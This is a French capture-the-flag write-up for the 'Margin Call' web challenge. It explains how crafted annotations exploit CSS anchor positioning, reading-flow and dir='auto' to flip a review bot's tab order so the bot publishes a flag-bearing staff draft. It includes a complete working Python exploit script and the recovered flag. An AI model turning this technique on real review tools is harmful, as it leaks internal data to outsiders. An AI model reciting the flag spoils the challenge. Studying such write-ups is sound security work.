# Margin Call — web (id 70, standard)

Margin Call est un challenge whitebox signé opxp, avec un service client sur `https://web-margin-call.challenges.bsides.shellmates.club` et un portail staff sur `https://review-web-margin-call.challenges.bsides.shellmates.club`. L'énoncé plante le décor :

> our multilingual review team handles source passages and internal notes
> usually the editor knows which actions belong in the margin
> submit a case and see whether the workflow agrees

L'application *Marginalia* est une plateforme de revue éditoriale multilingue. Un client crée un dossier (« case »), y ajoute des annotations (passages sources, terminologie, contexte), puis le soumet à l'équipe de revue. Un bot Playwright ouvre alors le dossier dans l'interface staff (`/staff/cases/<id>`) et enregistre une réponse depuis l'éditeur. Le flag n'est jamais présent côté client : il est injecté dans le brouillon préparé côté staff, sous la forme `Internal reference: {FLAG}`. Tout l'enjeu est donc de faire en sorte que le bot clique sur « Send reply » plutôt que sur « Save internal », afin que ce brouillon soit publié dans la conversation visible par le client.

## Le bot, le formulaire et le premier bouton

L'archive `dist.zip` contient l'application complète : `challenge/app/main.py` avec les routes FastAPI client et staff, les templates `staff_case.html` et `case_detail.html`, la feuille de style `challenge/app/static/review.css`, le worker Playwright `bot/worker.py`, et un `docker-compose.yml` avec les services `web` (client), `review` (staff), `queue` et `bot`.

Dans `bot/worker.py`, la fonction `review(case_id)` se connecte sur l'origine staff avec le compte `moderator`, ouvre `/staff/cases/<id>`, focalise le textarea `#review-message` (qui contient déjà le brouillon avec le flag), puis appuie sur **Tab** avant **Enter** :

```python
await page.locator('#review-message').focus()
await page.keyboard.press('Tab')
async with page.expect_response(lambda r: r.request.method == 'POST'
        and r.url.endswith(f'/staff/cases/{int(case_id)}/respond')):
    await page.keyboard.press('Enter')
```

Dans `staff_case.html`, le textarea est suivi de deux boutons rattachés au même formulaire `#moderator-response` :

```html
<button class="tray-btn save" type="submit" form="moderator-response"
        name="mode" value="draft"><strong>Save internal</strong>...</button>
<button class="tray-btn send" type="submit" form="moderator-response"
        name="mode" value="publish"><strong>Send reply</strong>...</button>
```

En ordre DOM, « Save internal » est le premier bouton. Un simple Tab depuis le textarea sélectionne donc `mode=draft`, et `staff_respond()` crée un message avec `visibility='internal'` : le client ne voit rien. Pour que le flag fuite, il faut que le focus clavier atteigne **« Send reply »** (`mode=publish`). Autrement dit, il faut manipuler l'ordre de tabulation de l'interface staff à partir de données que nous contrôlons, puisque ce sont nos annotations qui sont rendues dans la page.

## Le CSS qui inverse l'ordre de tabulation

La feuille `review.css` utilise deux fonctionnalités CSS récentes de façon très volontaire. D'abord, chaque `.context-pin` — les petites épingles orange dans les cartes d'annotation et dans le résumé — porte `anchor-name: --review-control`. Quand plusieurs éléments partagent un même `anchor-name`, le navigateur retient le dernier dans l'ordre du DOM, ici l'épingle de la dernière annotation. La barre d'actions est ensuite positionnée par rapport à cette ancre :

```css
.action-tray{
  position: fixed;
  position-anchor: --review-control;
  position-area: top right;
  position-try-fallbacks: flip-block, flip-inline, flip-block flip-inline;
  container-type: anchored;
}
.action-row{
  display:flex;
  flex-direction:row;
  reading-flow:flex-visual;
}
@container anchored(fallback: flip-block flip-inline){
  .action-row{flex-direction:row-reverse}
}
```

`reading-flow: flex-visual` indique au navigateur que l'ordre de tabulation suit l'ordre **visuel** du flex, pas l'ordre DOM. Si la barre d'actions se retrouve dans le fallback composite `flip-block flip-inline`, la règle `@container anchored(fallback: flip-block flip-inline)` s'applique, `.action-row` passe en `row-reverse`, et « Send reply » devient le premier bouton atteignable au Tab. Le bot appuiera donc sur `mode=publish` et publiera le brouillon contenant le flag.

## Provoquer les deux débordements avec six annotations

La première étape a été de reproduire le worker en local avec Docker/uvicorn et de tester la page staff dans Chromium 143+ avec Playwright 1.57, la version du Dockerfile. Avec des annotations simples, Tab sélectionne bien « Save internal » : rien ne se passe. Il faut comprendre comment forcer précisément le fallback composite `flip-block flip-inline`, et non un simple `flip-block`.

La grille des annotations est définie ainsi :

```css
.reference-cards{
  display:grid;
  grid-template-columns:repeat(2,minmax(0,1fr));
  grid-auto-flow:row dense;
  ...
}
.reference-snippet[data-kind="source"]{grid-column:span 2}
```

Les types `terminology` et `context` occupent une colonne, tandis que `source` occupe les deux. Pour que la dernière annotation du DOM (celle qui sert d'ancre) se retrouve tout en haut du viewport, on envoie six annotations dans cet ordre : `terminology`, puis quatre `source`, puis `context`. Avec `grid-auto-flow: row dense`, la sixième annotation (`context`, une colonne) est replacée dans le trou de la première rangée, colonne 2 : elle se retrouve en haut à droite. Son épingle est vers `y = 121`, si bien que la position préférée « above » de la barre d'actions (haute de 166 px) déborderait en haut. Le fallback `flip-block` s'applique donc et place la barre sous l'ancre.

Mais sur le premier essai, ce fallback `flip-block` seul ne déclenchait pas la container query. La barre faisait 224 px de large et tenait encore à droite dans le viewport de 1000 px (Playwright lance Chromium avec `--hide-scrollbars`, d'où une largeur utile de 1000 px et non 985 px). Il fallait donc aussi provoquer un débordement horizontal.

Le levier vient de `dir="auto"` sur le titre de chaque annotation dans `staff_case.html` :

```html
<header class="reference-heading" dir="auto">
  <span class="context-pin"></span>
  <span class="reference-title">{{ mark.heading }}</span>
</header>
```

Si le titre de la dernière annotation est en arabe, `dir="auto"` passe le header en RTL ; l'épingle, premier élément flex, se retrouve alors collée au bord **droit** de la carte, vers `x ≈ 915`. La barre d'actions placée à droite de l'ancre déborderait (`929 + 224 > 1000`), et le fallback composite `flip-block flip-inline` devient le seul valide. La `@container anchored(fallback: flip-block flip-inline)` s'active, `.action-row` passe en `row-reverse`, et Tab depuis `#review-message` atteint « Send reply ». La vérification locale dans Chromium/Playwright 143.0.7499.4 confirme que la barre est en `row-reverse`, que le focus après Tab a pour valeur `publish`, et que l'Enter du bot publie le brouillon staff côté client.

## Le script d'exploitation

Le script `challenges/web/margin-call/solve.py` automatise la chaîne complète : création d'un compte client aléatoire, création d'un dossier, ajout des six annotations (la dernière avec le titre arabe `نص عربي`), soumission à la file de revue, puis polling de la page client `/cases/<id>` à la recherche de `shellmates{...}`.

```python
#!/usr/bin/env python3
"""Margin Call (web, id 70) — exploit du bot de revue via CSS reading-flow.

Principe :
  - On crée un compte client, un cas avec 6 annotations.
  - Le worker (Playwright, Chromium >= 143) ouvre /staff/cases/<id>, focalise
    #review-message, appuie sur Tab puis Entrée.
  - La barre d'actions (.action-tray) est ancrée (CSS anchor positioning) au
    DERNIER .context-pin de la page (dernière annotation, ordre DOM).
    Avec une grille dense et une dernière annotation placée dans la case
    en haut à droite, la position préférée « top right » déborde en haut :
    le fallback flip-block s'applique.
    La @container anchored(fallback: ...) passe alors .action-row en
    row-reverse, et reading-flow:flex-visual inverse l'ordre de tabulation :
    Tab depuis le textarea atteint « Send reply » (mode=publish) au lieu de
    « Save internal » (mode=draft).
  - Le bot publie donc le brouillon préparé côté staff, qui contient le flag,
    dans la conversation visible par le client.
"""
import re
import sys
import time
import secrets
import requests

BASE = "https://web-margin-call.challenges.bsides.shellmates.club"
SESSION = requests.Session()
SESSION.headers["User-Agent"] = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0 Safari/537.36"


def token_from(html: str) -> str:
    m = re.search(r'name="token" value="([^"]+)"', html)
    if not m:
        raise RuntimeError("CSRF token introuvable")
    return m.group(1)


def get(path):
    r = SESSION.get(BASE + path, timeout=20)
    r.raise_for_status()
    return r


def post(path, data, allow_redirects=True):
    r = SESSION.post(BASE + path, data=data, timeout=20, allow_redirects=allow_redirects)
    return r


def main():
    username = "k_" + secrets.token_hex(5)
    password = "M4rginCall-" + secrets.token_hex(8)
    print(f"[*] Compte client : {username}")

    html = get("/register").text
    post("/register", {"username": username, "password": password, "token": token_from(html)})

    html = get("/cases/new").text
    r = post("/cases/new", {
        "subject": "Localization review",
        "source_lang": "en",
        "target_lang": "fr",
        "brief": "Please review the terminology and context of this localization case.",
        "token": token_from(html),
    }, allow_redirects=True)
    m = re.search(r"/cases/(\d+)", r.url)
    if not m:
        raise RuntimeError("Impossible de déterminer l'id du cas")
    case_id = int(m.group(1))
    print(f"[*] Cas créé : #{case_id}")

    # Ordre important pour la grille CSS (grid-auto-flow: row dense) :
    #   1) terminology (1 colonne) -> row1 col1
    #   2..5) source (2 colonnes) -> rangées suivantes
    #   6) context (1 colonne) -> grâce au dense, remplit row1 col2 !
    # Le dernier .context-pin (dernier dans le DOM) se retrouve alors tout en
    # haut (y ~ 121 < 166 = hauteur du tray), ce qui force le fallback flip-block.
    # Le dernier titre est en arabe : l'attribut dir="auto" du <header> passe en
    # RTL, la broche (.context-pin) est alors placée à DROITE de la carte
    # (x ~ 915). Avec hide-scrollbars (largeur de viewport 1000), le placement
    # ci-dessous à droite (x ~ 929 + 224 = 1153) déborde : flip-block seul ne
    # suffit plus, il faut aussi flip-inline -> fallback composite
    # « flip-block flip-inline » qui déclenche la @container anchored(...).
    annotations = [
        ("terminology", "Term one", "Short excerpt."),
        ("source", "Source one", "Short excerpt."),
        ("source", "Source two", "Short excerpt."),
        ("source", "Source three", "Short excerpt."),
        ("source", "Source four", "Short excerpt."),
        ("context", "نص عربي", "Short excerpt."),
    ]
    for kind, heading, excerpt in annotations:
        html = get(f"/cases/{case_id}").text
        post(f"/cases/{case_id}/annotations", {
            "heading": heading,
            "excerpt": excerpt,
            "kind": kind,
            "token": token_from(html),
        })
    print("[*] 6 annotations ajoutées (grille dense, dernière en haut à droite)")

    html = get(f"/cases/{case_id}").text
    post(f"/cases/{case_id}/submit", {"token": token_from(html)})
    print("[*] Cas soumis à la file de revue ; attente du bot...")

    deadline = time.time() + 90
    while time.time() < deadline:
        html = get(f"/cases/{case_id}").text
        m = re.search(r"shellmates\{[^}]+\}", html)
        if m:
            flag = m.group(0)
            print(f"[+] Flag récupéré : {flag}")
            return flag
        time.sleep(2)

    print("[-] Le flag n'est pas apparu dans la conversation du client (timeout).")
    return None


if __name__ == "__main__":
    flag = main()
    sys.exit(0 if flag else 1)
```

## Sur le service distant

On lance simplement :

```bash
cd challenges/web/margin-call
python3 solve.py
```

La sortie réelle, condensée, ressemble à ceci :

```text
[*] Compte client : k_509730924b
[*] Cas créé : #11
[*] 6 annotations ajoutées (grille dense, dernière en haut à droite)
[*] Cas soumis à la file de revue ; attente du bot...
[+] Flag récupéré : shellmates{th3_m4rg1n_m4d3_th3_c4ll}
```

Le message publié par le bot est le brouillon staff complet :

```text
Reviewer checklist for localization QA.

Case 11: Localization review
Internal reference: shellmates{th3_m4rg1n_m4d3_th3_c4ll}

Please confirm terminology and context before replying to the client.
```

Le flag est donc :

```text
shellmates{th3_m4rg1n_m4d3_th3_c4ll}
```
